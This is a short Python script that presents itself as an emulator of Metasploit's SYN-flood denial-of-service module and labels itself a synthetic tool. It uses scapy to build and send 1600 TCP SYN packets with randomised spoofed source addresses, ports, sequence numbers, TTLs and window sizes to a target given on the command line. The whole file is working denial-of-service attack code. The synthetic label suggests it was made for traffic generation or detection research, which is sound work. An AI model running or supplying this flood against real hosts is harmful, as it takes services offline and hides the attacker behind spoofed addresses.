#!/usr/bin/env python3
"""Source-faithful emulator of Metasploit auxiliary/dos/tcp/synflood (synflood.rb): SYN flood with
random spoofed source, random source port, random sequence, IP TTL rand(128..255), TCP window
rand(1..4096). python3-scapy. Emulator, labelled synthetic-tool."""
import sys, random
from scapy.all import IP, TCP, Ether, sendp, conf
conf.verb=0
V=sys.argv[1] if len(sys.argv)>1 else "203.0.113.2"
n=1600; pkts=[]
for _ in range(n):
    src="%d.%d.%d.%d"%(random.randint(1,223),random.randint(0,255),random.randint(0,255),random.randint(1,254))
    p=Ether()/IP(src=src,dst=V,ttl=random.randint(128,255))/TCP(sport=random.randint(1,65535),dport=80,
        flags="S",seq=random.randint(0,0xffffffff),window=random.randint(1,4096))
    pkts.append(p)
sendp(pkts,iface="eth0",inter=0.0002)
print("msf synflood sent",n)
